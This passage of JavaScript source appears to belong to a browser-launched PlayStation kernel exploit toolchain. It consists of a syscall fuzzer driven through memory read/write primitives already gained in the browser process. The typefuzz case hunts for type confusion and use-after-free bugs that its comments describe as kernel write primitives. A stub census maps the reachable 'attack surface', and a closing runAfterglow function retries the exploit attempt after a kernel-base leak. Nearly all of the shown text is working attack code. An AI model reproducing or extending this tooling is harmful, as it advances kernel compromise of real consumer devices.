    } else if (busy) {
      const d0 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d0 = d0.rv; res.s0 = mk.gi32(stb, 0);
      mk.spin(gap);
      mk.call(S.write, fdW, one.at, 1);
      res.poll = poll();
      const d1 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d1 = d1.rv; res.s1 = mk.gi32(stb, 0);
    } else {
      mk.spin(gap);
      mk.call(S.write, fdW, one.at, 1);
      res.poll = poll();
      const d1 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d1 = d1.rv; res.s1 = mk.gi32(stb, 0);
      const d2 = mk.call(FZAIO.del, idb.at, 1, stb.at);
      res.d2 = d2.rv; res.s2 = mk.gi32(stb, 0);
    }
    mk.close(fdW); mk.close(fdR);
    return res;
  };

  /* Sony syscall arguments travel in the ordinary six registers and the
     handler reads them through the kernel's uap array -- arg0 at [uap+0],
     arg1 at [uap+8], and so on. They do NOT take one pointer to a packed
     struct, which is what the first two builds assumed. The hardware run
     settled it: passing a block returned EINVAL while passing the name and
     the attr as two separate arguments created the flag (id 98). So every
     call below passes values, one per register, in the handler's own order.

     A fresh object's id comes back in rax. A pblk() is still used where a
     buffer is genuinely wanted (a name string, a copyout target), never as
     an argument container. */
  const pblk = function (n) { return alloc(n); };
  /* The create calls copy a fixed 0x20 bytes out of the name pointer, so the
     string gets its own page-safe block rather than sitting at the end of a
     tight allocation. */
  const nmblk = function (s) {
    const b = pblk(0x40);
    for (let i = 0; i < s.length && i < 0x3f; i++) b.u8[i] = s.charCodeAt(i) & 0xff;
    return b;
  };

  const evfCase = function () {
    const res = {};
    const nm = nmblk("kp_evf_" + (Date.now() & 0xffff));
    /* create(name, attr): attr 0 is legal and leaves the flag unset. */
    const c = mk.call(FZNR.evf_create, nm.at, 0);
    res.create = c.rv;
    if (c.rv < 0) {
      if (c.nostub) res.nostub = 1;
      if (c.err !== undefined) res.err = c.err;
      return res;
    }
    const id = c.rv >>> 0;
    res.id = id;
    /* set/clear(id, value) */
    res.set = mk.call(FZNR.evf_set, id, 1).rv;
    res.clear = mk.call(FZNR.evf_clear, id, 0).rv;
    /* delete/close(id) */
    res.del1 = mk.call(FZNR.evf_delete, id).rv;
    res.del2 = mk.call(FZNR.evf_delete, id).rv;
    res.close = mk.call(FZNR.evf_close, id).rv;
    return res;
  };

  const osemCase = function () {
    const res = {};
    const nm = nmblk("kp_osem_" + (Date.now() & 0xffff));
    /* create(name, attr, init, max) -- four registers, so this case is also
       the proof that the fourth argument arrives at all. */
    const c = mk.call(FZNR.osem_create, nm.at, 0, 0, 1);
    res.create = c.rv;
    if (c.rv < 0) {
      if (c.nostub) res.nostub = 1;
      if (c.err !== undefined) res.err = c.err;
      return res;
    }
    const id = c.rv >>> 0;
    res.id = id;
    /* post/trywait(id, count) */
    res.post = mk.call(FZNR.osem_post, id, 1).rv;
    res.trywait = mk.call(FZNR.osem_trywait, id, 1).rv;
    res.del1 = mk.call(FZNR.osem_delete, id).rv;
    res.del2 = mk.call(FZNR.osem_delete, id).rv;
    res.close = mk.call(FZNR.osem_close, id).rv;
    return res;
  };

  const namedobjCase = function () {
    const res = {};
    const nm = nmblk("kp_no_" + (Date.now() & 0xffff));
    /* create(name, attr, type); delete(id, type as a u16). Type 0 is the
       only value we can justify without a header, so both calls agree on it. */
    const c = mk.call(FZNR.namedobj_create, nm.at, 0, 0);
    res.create = c.rv;
    if (c.rv < 0) {
      if (c.nostub) res.nostub = 1;
      if (c.err !== undefined) res.err = c.err;
      return res;
    }
    const id = c.rv >>> 0;
    res.id = id;
    res.del1 = mk.call(FZNR.namedobj_delete, id, 0).rv;
    res.del2 = mk.call(FZNR.namedobj_delete, id, 0).rv;
    return res;
  };

  const blockpoolCase = function () {
    const res = {};
    /* open(flags): only 0x500000 may be set, so 0 is accepted. */
    const c = mk.call(FZNR.blockpool_open, 0);
    res.open = c.rv;
    if (c.rv < 0) {
      if (c.nostub) res.nostub = 1;
      if (c.err !== undefined) res.err = c.err;
      return res;
    }
    res.id = c.rv >>> 0;
    /* map(offset, size, ..., ...) and friends check their numbers against the
       pool window, whose base userland cannot know, so zeroed arguments are
       refused by the range test before any pointer is followed. */
    res.map = mk.call(FZNR.blockpool_map, 0, 0, 0, 0, 0).rv;
    res.unmap = mk.call(FZNR.blockpool_unmap, 0, 0, 0).rv;
    res.move = mk.call(FZNR.blockpool_move, 0, 0, 0, 0).rv;
    return res;
  };

  const uctxCase = function () {
    const res = {};
    const tidb = alloc(8);
    const sb = mk.call(S.thr_self, tidb.at);
    let tid = mk.g32(tidb, 0);
    if (!tid && sb.rv > 0) tid = sb.rv >>> 0;
    res.tid = tid;
    /* get(tid, buffer): the copyout is a fixed 0x4c0 bytes, so the buffer
       must cover it. The suspend/resume pair is left out on purpose: aimed
       at our own thread it would park the caller and look exactly like an
       oracle freeze. */
    const buf = alloc(0x500);
    res.get = mk.call(FZNR.thr_get_ucontext, tid, buf.at).rv;
    res.getBad = mk.call(FZNR.thr_get_ucontext, 0x7fffffff, buf.at).rv;
    return res;
  };

  const vqallCase = function () {
    const res = {};
    const buf = alloc(0x100);
    /* query_all(out buffer, bytes per entry (capped at 0x48), max entries,
       count-out pointer, and a 0x40000000 tag that must be exact). */
    const cnt = alloc(8);
    res.vq = mk.call(FZNR.virtual_query_all, buf.at, 0x48, 1, cnt.at, 0x40000000).rv;
    res.n = mk.g32(cnt, 0);
    /* virtual_query(address, length, out buffer, out length) pointed at our
       own heap, so the walk stays inside a mapping we know is there. */
    const out = alloc(0x80);
    res.vq1 = mk.call(FZNR.virtual_query, buf.at, 0x48, out.at, 0x48).rv;
    /* mname(address, length, user buffer the kernel READS 0x20 bytes from).
       Address 0 sits below the pool window, so this lands on the range check. */
    res.mname = mk.call(FZNR.mname, 0, 0x40, buf.at).rv;
    return res;
  };

  const uevtCase = function () {
    const res = {};
    const o1 = alloc(0x20), o2 = alloc(0x20), o3 = alloc(0x20);
    /* set_uevt is a bare `xor eax,eax; ret` in 14.04 - nothing to pass. */
    res.uevt = mk.call(FZNR.set_uevt).rv;
    /* utc/localtime(time, out, out, out); every out pointer is optional, and
       a real timestamp keeps the timezone lookup off its "no such zone" exit. */
    res.utc = mk.call(FZNR.utc_to_localtime, 0x5f000000, o1.at, o2.at, o3.at).rv;
    res.l2u = mk.call(FZNR.localtime_to_utc, 0x5f000000, o1.at, o2.at, o3.at).rv;
    return res;
  };

  const thrnameCase = function () {
    const res = {};
    const tidb = alloc(8);
    const sb = mk.call(S.thr_self, tidb.at);
    let tid = mk.g32(tidb, 0);
    if (!tid && sb.rv > 0) tid = sb.rv >>> 0;
    const buf = alloc(0x80);
    res.tid = tid;
    /* get_name(tid, out buffer); the kernel copies strlen+1 bytes. */
    res.name = mk.call(FZNR.thr_get_name, tid, buf.at).rv;
    /* chicken switches are OR-ed into the proc flags, so the argument is a
       mask word -- 0 leaves the process untouched. Passing a buffer address
       here would OR that address into the flags, which is why it is a number. */
    res.chicken = mk.call(FZNR.set_chicken_switches, 0).rv;
    res.cpumode = mk.call(FZNR.cpumode_yield).rv;
    /* get_phys_page_size(address, out qword); the address must be page
       aligned or the handler refuses it with EPERM. */
    const ps = alloc(8);
    res.page = mk.call(FZNR.get_phys_page_size, 0x1000, ps.at).rv;
    res.ps = mk.g32(ps, 0);
    return res;
  };

  const mutateCase = function () {
    const res = {};
    let nr = pnum("nr", 0);
    const seedIn = pnum("seed", 1) >>> 0 || 1;
    if (!nr) nr = FZ_UNGATED[seedIn % FZ_UNGATED.length];
    const narg = Math.max(1, Math.min(6, pnum("narg", 3)));
    let seed = seedIn;
    const pool = [0, 1, -1, 0x1000, 0x7fffffff, -2];
    const b0 = alloc(0x100), b1 = alloc(0x100);
    const addr = [b0.at, b1.at, plus(b0.at, 0x40), plus(b1.at, 0x80)];
    const args = [];
    for (let i = 0; i < narg; i++) {
      seed = (seed * 1103515245 + 12345) >>> 0;
      if ((seed % 10) < 6) args.push(pool[seed % pool.length]);
      else args.push(addr[seed % addr.length]);
    }
    res.nr = nr; res.narg = narg;
    res.args = args.map(function (a) { return typeof a === "number" ? a : text(a); });
    const r = mk.call.apply(null, [nr].concat(args));
    res.rv = r.rv;
    if (r.err !== undefined) res.err = r.err;
    if (r.nostub) res.nostub = true;
    return res;
  };

  /* One-off diagnostic, not part of the numbered sweep. It is the ABI proof
     the fuzzer rests on, so it stays after the sweep is fixed:
       - a no-argument Sony call that must answer (is_in_sandbox -> 0 or 1)
       - evf_create with a legal attr, then with a forbidden attr bit
       - the same call in the old "one pointer to a struct" shape
     If legal attr creates and forbidden attr is rejected, then arg1 really
     is the attr and the register argument model is confirmed end to end.
     Every step prints its line before it runs, so a step that never finishes
     is named by the last line on the host. */
  const diagCase = function () {
    const res = {};
    const step = function (name, fn) {
      A("fuzz  diag " + name + " ...");
      let r;
      try { r = fn(); } catch (e) { r = "threw:" + String((e && e.message) || e); }
      A("fuzz  diag " + name + " = " + JSON.stringify(r));
      res[name] = r;
      return r;
    };
    const box = function (r) {
      return { rv: r.rv, err: r.err, nostub: r.nostub ? 1 : 0 };
    };

    /* 585 is_in_sandbox: reads the process flags, returns 0 or 1, never an
       error. It proves the handler is reachable with no arguments at all. */
    step("sandbox", function () { return box(mk.call(585)); });

    /* 643 set_chicken_switches: ORs a mask into the proc flags, so 0 is the
       only value that leaves the process untouched. */
    step("chicken0", function () {
      return box(mk.call(FZNR.set_chicken_switches, 0));
    });

    const nb = nmblk("kp_diag_" + (Date.now() & 0xffff));

    /* Legal attr: this must create, and the id must come back in rax. */
    let id = -1;
    step("evfCreate", function () {
      const r = mk.call(FZNR.evf_create, nb.at, 0);
      if (r.rv >= 0) id = r.rv >>> 0;
      return box(r);
    });

    /* Legal attr 0x100: bit 8 is inside the allowed mask 0x133, and it is the
       one bit that takes the "exclusive" branch ([obj+0x50]=1 plus a call to
       caad3f90). Creating here proves that branch works too. */
    step("evfAttr100", function () {
      const r = mk.call(FZNR.evf_create, nb.at, 0x100);
      if (r.rv >= 0) res._evf100 = r.rv >>> 0;
      return box(r);
    });

    /* Forbidden attr bit 0x4: bit 2 is inside the mask 0xfffffecc, so this
       must be EINVAL. That rejection is the proof that the second register
       really is the attribute word and not something we happen to pass. */
    step("evfAttrBad", function () {
      return box(mk.call(FZNR.evf_create, nb.at, 0x4));
    });

    /* The other two rejections the handler makes on the attr word, so the
       mask model is checked in all three shapes. */
    step("evfAttrLow", function () {
      return box(mk.call(FZNR.evf_create, nb.at, 3));
    });
    step("evfAttrMid", function () {
      return box(mk.call(FZNR.evf_create, nb.at, 0x30));
    });

    /* The shape the earlier builds used: arg0 was a pointer to a block that
       held the name pointer. It creates, because arg0 is just "a pointer to a
       readable NUL-terminated string" and that block happens to contain one --
       which is exactly why the block form looked plausible for two builds. */
    step("evfBlockShape", function () {
      const at = pblk(0x20);
      mk.ptr(at, 0, nb.at);
      const r = mk.call(FZNR.evf_create, at.at, 0);
      if (r.rv >= 0) res._evfBlk = r.rv >>> 0;
      return box(r);
    });

    /* Four registers in one call: osem_create(name, attr, init, max). A
       created semaphore here proves arguments 3 and 4 arrive, which the
       object cases depend on. */
    step("osemCreate", function () {
      const nm2 = nmblk("kp_diag_s_" + (Date.now() & 0xffff));
      const r = mk.call(FZNR.osem_create, nm2.at, 0, 0, 1);
      if (r.rv >= 0) res._osemId = r.rv >>> 0;
      return box(r);
    });

    if (res._osemId !== undefined) {
      step("osemDelete", function () {
        return box(mk.call(FZNR.osem_delete, res._osemId));
      });
      delete res._osemId;
    }
    /* Close every flag this run created, including the two legal-attr ones and
       the block-shape one, so a diag run leaves nothing behind. */
    const flags = [];
    if (id >= 0) flags.push(id);
    if (res._evf100 !== undefined) flags.push(res._evf100);
    if (res._evfBlk !== undefined) flags.push(res._evfBlk);
    delete res._evf100; delete res._evfBlk;
    if (flags.length) {
      step("evfCleanup", function () {
        const rv = [];
        for (let i = 0; i < flags.length; i++) rv.push(mk.call(FZNR.evf_delete, flags[i]).rv);
        return rv;
      });
    }
    return res;
  };

  /* Cross-family id confusion.

     evf, osem and the AIO requests all publish their ids through the same idt
     at proc+0xab8, and every handler looks its id up in that table before it
     knows what kind of object the id names. So an evf id handed to osem_post
     reaches the osem code with an evf object behind it. If any handler trusts
     the table entry without re-checking the object type, that is a type
     confusion, and a type confusion in a kernel that copies through the
     object is a write primitive.

     Nothing here allocates in the kernel except the four creates, and the
     stale phase only touches ids this same run already created. Each call
     prints its own line before it runs, so a freeze is named by the last line
     on the host. No wait/blocking variant is used: trywait cannot sleep. */
  const typefuzzCase = function () {
    const res = {};
    const log = [];
    const run = function (label, fn) {
      A("typefuzz " + label + " ...");
      let r;
      try { r = fn(); } catch (e) {
        r = { rv: "threw", why: String((e && e.message) || e) };
      }
      const s = (r && r.rv !== undefined)
        ? (r.rv + (r.err !== undefined ? "/e" + r.err : "") + (r.nostub ? "/nostub" : ""))
        : String(r);
      A("typefuzz " + label + " = " + s);
      log.push(label + "=" + s);
      return r;
    };

    const tag = (Date.now() & 0xffff);
    const nE = nmblk("tf_e" + tag), nS = nmblk("tf_s" + tag), nN = nmblk("tf_n" + tag);
    const buf = alloc(0x500);
    /* Both waits take arguments past the id, and both reject the call before
       they ever look the id up if those arguments are missing -- which is what
       every EINVAL in the p29 and p30 runs was.

         evf_trywait(id, value_out, flags, timeout_out)
             flags is mask-checked: (flags & 3) must be 1 or 2 (0 and 3 are
             rejected), and (flags & 0x30) must not be 0x30. value_out must be
             non-null. 1 is the plain "wait for set" mode.
         osem_trywait(id, count)
             count must be > 0.

       With those arguments the wait logic is actually reached, which is the
       only part of the lifecycle p29 and p30 did not cover. */
    const out = alloc(0x40);
    let eId = -1, sId = -1, nId = -1;

    run("mk-evf", function () {
      const r = mk.call(FZNR.evf_create, nE.at, 0);
      if (r.rv >= 0) eId = r.rv >>> 0;
      return r;
    });
    run("mk-osem", function () {
      const r = mk.call(FZNR.osem_create, nS.at, 0, 0, 1);
      if (r.rv >= 0) sId = r.rv >>> 0;
      return r;
    });
    run("mk-named", function () {
      const r = mk.call(FZNR.namedobj_create, nN.at, 0, 0);
      if (r.rv >= 0) nId = r.rv >>> 0;
      return r;
    });
    res.ids = [eId, sId, nId];

    /* Every id handed to every sibling handler, in the order that does the
       least damage first. A handler that returns ENOENT is re-checking the
       type; one that returns 0 has accepted a foreign object. */
    const ids = [["e", eId], ["s", sId], ["n", nId]];
    for (let i = 0; i < ids.length; i++) {
      const t = ids[i][0], id = ids[i][1];
      if (id < 0) continue;
      run("evf_set(" + t + ")", function () { return mk.call(FZNR.evf_set, id, 1); });
      run("evf_clear(" + t + ")", function () { return mk.call(FZNR.evf_clear, id, 0); });
      run("evf_trywait(" + t + ")", function () { return mk.call(FZNR.evf_trywait, id, out.at, 1, 0); });
      run("osem_post(" + t + ")", function () { return mk.call(FZNR.osem_post, id, 1); });
      run("osem_trywait(" + t + ")", function () { return mk.call(FZNR.osem_trywait, id, 1); });
      run("namedobj_delete(" + t + ")", function () { return mk.call(FZNR.namedobj_delete, id, 0); });
      run("ucontext(" + t + ")", function () { return mk.call(FZNR.thr_get_ucontext, id, buf.at); });
    }

    /* Tear the objects down through their own families, then use every id
       again. A stale id that still resolves is a use-after-free: the object is
       freed but the table entry still points at it. */
    if (eId >= 0) run("del-evf", function () { return mk.call(FZNR.evf_delete, eId); });
    if (sId >= 0) run("del-osem", function () { return mk.call(FZNR.osem_delete, sId); });
    if (nId >= 0) run("del-named", function () { return mk.call(FZNR.namedobj_delete, nId, 0); });

    if (eId >= 0) {
      run("stale-set-evf", function () { return mk.call(FZNR.evf_set, eId, 1); });
      run("stale-trywait-evf", function () { return mk.call(FZNR.evf_trywait, eId, out.at, 1, 0); });
      run("stale-del-evf", function () { return mk.call(FZNR.evf_delete, eId); });
      run("stale-uctx-evf", function () { return mk.call(FZNR.thr_get_ucontext, eId, buf.at); });
    }
    if (sId >= 0) {
      run("stale-post-osem", function () { return mk.call(FZNR.osem_post, sId, 1); });
      run("stale-trywait-osem", function () { return mk.call(FZNR.osem_trywait, sId, 1); });
      run("stale-del-osem", function () { return mk.call(FZNR.osem_delete, sId); });
    }
    if (nId >= 0) {
      run("stale-del-named", function () { return mk.call(FZNR.namedobj_delete, nId, 0); });
    }
    res.log = log.length;
    return res;
  };

  /* Stub census.

     Every Sony syscall is reached through a 16-byte libkernel_web stub:

         48 c7 c0 <nr32>      mov rax, <number>
         49 89 ca             mov r10, rcx
         0f 05                syscall

     fuzzResolve only looks for the handful of numbers a case needs. This case
     instead sweeps the whole libkernel mapping and reports every stub it can
     see, so the reachable surface is measured rather than assumed. That matters
     for the port: if 14.04's libkernel_web exposes a stub 14.02's did not, that
     number is new attack surface we have never looked at, and if it exposes
     fewer, the census says which of our lanes were never actually reachable.

     Nothing here calls the kernel at all -- it is a read of the library image,
     so the case cannot destabilise anything.

     The scan is sliced on purpose. Every launch.html load pins about 137 MB in
     the browser process for the life of that process (promotion is off), so
     after a dozen runs the browser is short of memory and a long scan is the
     thing that finally fails. &from= and &limit= are byte offsets into
     libkernel, so the sweep can be done in pieces on a tired browser. The
     default window is the whole table (0..0x4000), one byte at a time. */
  const stubsCase = function () {
    const c = host();
    const res = {};
    const base = c.libkernelBase;
    if (!base) { res.noBase = 1; return res; }
    const from = phex("from", 0);
    /* One byte by default: four of the 298 superset stubs are not 16-aligned,
       so a 16-step scan silently loses them. The whole table sits in text
       0x479..0x2ba0, so the default window (0..0x4000) covers all of it for
       16K reads -- cheap even on a tired browser. &from=/&limit=/&step= still
       slice it when a full sweep is too much for one page load. */
    const step = Math.max(1, pnum("step", 1) | 0);
    const limit = phex("limit", 0x4000);
    const end = from + limit;
    const found = {};
    let hits = 0, unaligned = 0;
    let mark = from;
    for (let o = from; o < end; o += step) {
      const q = c.p.read8(base.add32(o));
      if ((q.low & 0x00ffffff) === 0xc0c748 && (q.hi >>> 24) === 0x49) {
        const n = ((q.low >>> 24) | ((q.hi & 0x00ffffff) << 8)) >>> 0;
        hits++;
        if (o % 16) unaligned++;
        if (!found[n]) found[n] = base.add32(o);
      }
      if (o - mark >= 0x40000) {
        mark = o;
        A("stubs +0x" + (o - from).toString(16) + " of 0x" + limit.toString(16)
          + " hits=" + hits);
      }
    }
    const nums = [];
    for (const k in found) nums.push(parseInt(k, 10));
    nums.sort(function (a, b) { return a - b; });
    res.from = from;
    res.limit = limit;
    res.step = step;
    res.hits = hits;
    res.count = nums.length;
    res.min = nums.length ? nums[0] : -1;
    res.max = nums.length ? nums[nums.length - 1] : -1;
    res.unaligned = unaligned;

    /* Compact ranges, so 680 possible numbers fit on a television screen. */
    res.ranges = compactRanges(nums);

    /* The Sony range on its own, because that is the part we audit. */
    const sony = [];
    for (let k = 0; k < nums.length; k++) if (nums[k] >= 500) sony.push(nums[k]);
    res.sony = sony.join(",");
    res.sonyCount = sony.length;

    /* The decisive comparison. "missing" is the superset minus what is loaded
       -- those syscalls the browser simply cannot reach. "extra" is a stub
       that is loaded but absent from the offline table, which would mean new
       surface the static audit never saw. Only meaningful on a full sweep. */
    const have = {};
    for (let k = 0; k < nums.length; k++) have[nums[k]] = 1;
    const miss = [], extra = [];
    for (let k = 0; k < SUPERSET.length; k++) if (!have[SUPERSET[k]]) miss.push(SUPERSET[k]);
    for (let k = 0; k < nums.length; k++) if (SUPERSET.indexOf(nums[k]) < 0) extra.push(nums[k]);
    const full = (from === 0 && end >= 0x2c00);
    res.full = full;
    if (full) {
      res.missing = compactRanges(miss);
      res.missingCount = miss.length;
    }
    res.extra = compactRanges(extra);
    res.extraCount = extra.length;

    /* Cache the addresses so a later case in the same page load gets them free. */
    for (let k = 0; k < nums.length; k++) {
      if (!STATE.stubs[nums[k]]) STATE.stubs[nums[k]] = found[nums[k]];
    }
    return res;
  };

  const CASES = [
    { name: "aio-late",     fn: function () { return aioCase(0, 0, 0); } },
    { name: "aio-early",    fn: function () { return aioCase(0, 1, 0); } },
    { name: "aio-busy",     fn: function () { return aioCase(0, 0, 1); } },
    { name: "aio-gap50",    fn: function () { return aioCase(50, 0, 0); } },
    { name: "aio-gap200",   fn: function () { return aioCase(200, 0, 0); } },
    { name: "aio-early100", fn: function () { return aioCase(100, 1, 0); } },
    { name: "aio-cmd4097",  fn: function () { return aioCase(50, 0, 0, 4097); } },
    { name: "evf-lifecycle",       fn: evfCase },
    { name: "osem-lifecycle",      fn: osemCase },
    { name: "namedobj-lifecycle",  fn: namedobjCase },
    { name: "blockpool-lifecycle", fn: blockpoolCase },
    { name: "ucontext",    fn: uctxCase },
    { name: "vqall",       fn: vqallCase },
    { name: "uevt",        fn: uevtCase },
    { name: "thrname",     fn: thrnameCase },
    { name: "mutate",      fn: mutateCase },
    { name: "typefuzz",    fn: typefuzzCase },
    { name: "stubs",       fn: stubsCase },
  ];

  /* ---- resolve every stub a case might need, and report what is absent ---- */
  const need = [FZAIO.pair, FZAIO.submit, FZAIO.del, FZAIO.poll, S.open, S.close,
    S.write, S.thr_self, S.ioctl];
  for (const k in FZNR) need.push(FZNR[k]);
  for (let i = 0; i < FZ_UNGATED.length; i++) need.push(FZ_UNGATED[i]);
  const uniq = [];
  const seenNr = {};
  for (let i = 0; i < need.length; i++) {
    if (seenNr[need[i]] === 1) continue;
    seenNr[need[i]] = 1; uniq.push(need[i]);
  }
  const miss = fuzzResolve(uniq);
  const fmtNums = function (a) {
    const out = [];
    let i = 0;
    while (i < a.length) {
      let j = i;
      while (j + 1 < a.length && a[j + 1] === a[j] + 1) j++;
      out.push(j - i >= 2 ? (a[i] + "-" + a[j]) : (i === j ? String(a[i]) : (a[i] + "," + a[j])));
      i = j + 1;
    }
    return out.join(",");
  };
  A("fuzz  stubs missing=[" + fmtNums(miss) + "]");

  if (pget("case", "") === "list") {
    /* Four per line so the whole table fits the television without wrapping
       at all -- the wrap path is a fallback, not the normal case. */
    for (let i = 0; i < CASES.length; i += 4) {
      const row = [];
      for (let j = i; j < i + 4 && j < CASES.length; j++) {
        row.push((j + 1) + ":" + CASES[j].name);
      }
      A("fuzz  cases " + row.join(" "));
    }
    out.ok = true;
    return out;
  }

  let idx = pnum("step", 0);
  let name = pget("case", "");
  if (name === "diag") {
    A("fuzz  start case=diag");
    const r = diagCase();
    A("fuzz  result " + JSON.stringify(r));
    A("fuzz  done case=diag");
    out.case = "diag"; out.ok = true; out.result = r;
    return out;
  }
  if (!name && idx > 0) name = CASES[idx - 1] ? CASES[idx - 1].name : "";
  if (!name) { A("fuzz  no case -- pass step=1.." + CASES.length + " or case=list"); return out; }
  if (!idx) {
    for (let i = 0; i < CASES.length; i++) if (CASES[i].name === name) { idx = i + 1; break; }
  }
  const chosen = CASES[idx - 1];
  if (!chosen || chosen.name !== name) { A("fuzz  unknown case " + name); return out; }

  A("fuzz  start step=" + idx + " case=" + name
    + " gap=" + pget("gap", "auto") + " early=" + pget("early", "auto")
    + " busy=" + pget("busy", "auto") + " cmd=" + pget("cmd", "auto")
    + " nr=" + pnum("nr", 0) + " seed=" + pnum("seed", 1));
  out.step = idx; out.case = name;

  let result;
  try { result = chosen.fn(); }
  catch (e) {
    A("fuzz  threw " + String((e && e.message) || e));
    out.ok = false;
    return out;
  }
  A("fuzz  result " + JSON.stringify(result));
  A("fuzz  done step=" + idx + " case=" + name);
  out.ok = true;
  out.result = result;
  return out;
}

/* An attempt that fell short leaves its handles live, and those are only
   defused once step 10 is reached -- so stopping on a recoverable miss is the
   worst of both: nothing gained, and a process that hangs when the page goes
   away. The kernel base survives in STATE, so a second attempt skips the leak
   and costs only triggers. A spent budget, or anything that already touched
   the kernel, is not retried. */
export async function runAfterglow(ctx, opts) {
  const max = (opts && opts.tries) || 4;
  for (let n = 1; n <= max; n++) {
    const r = await attempt(ctx, opts);
    if (r) return r;
    if (!STATE.retry) return false;
    if (n === max) { say("gave up after " + n + " attempts"); return false; }
    say("attempt " + n + " fell short -- going again");
    await new Promise(function (ok) { setTimeout(ok, 400); });
  }
  return false;
}
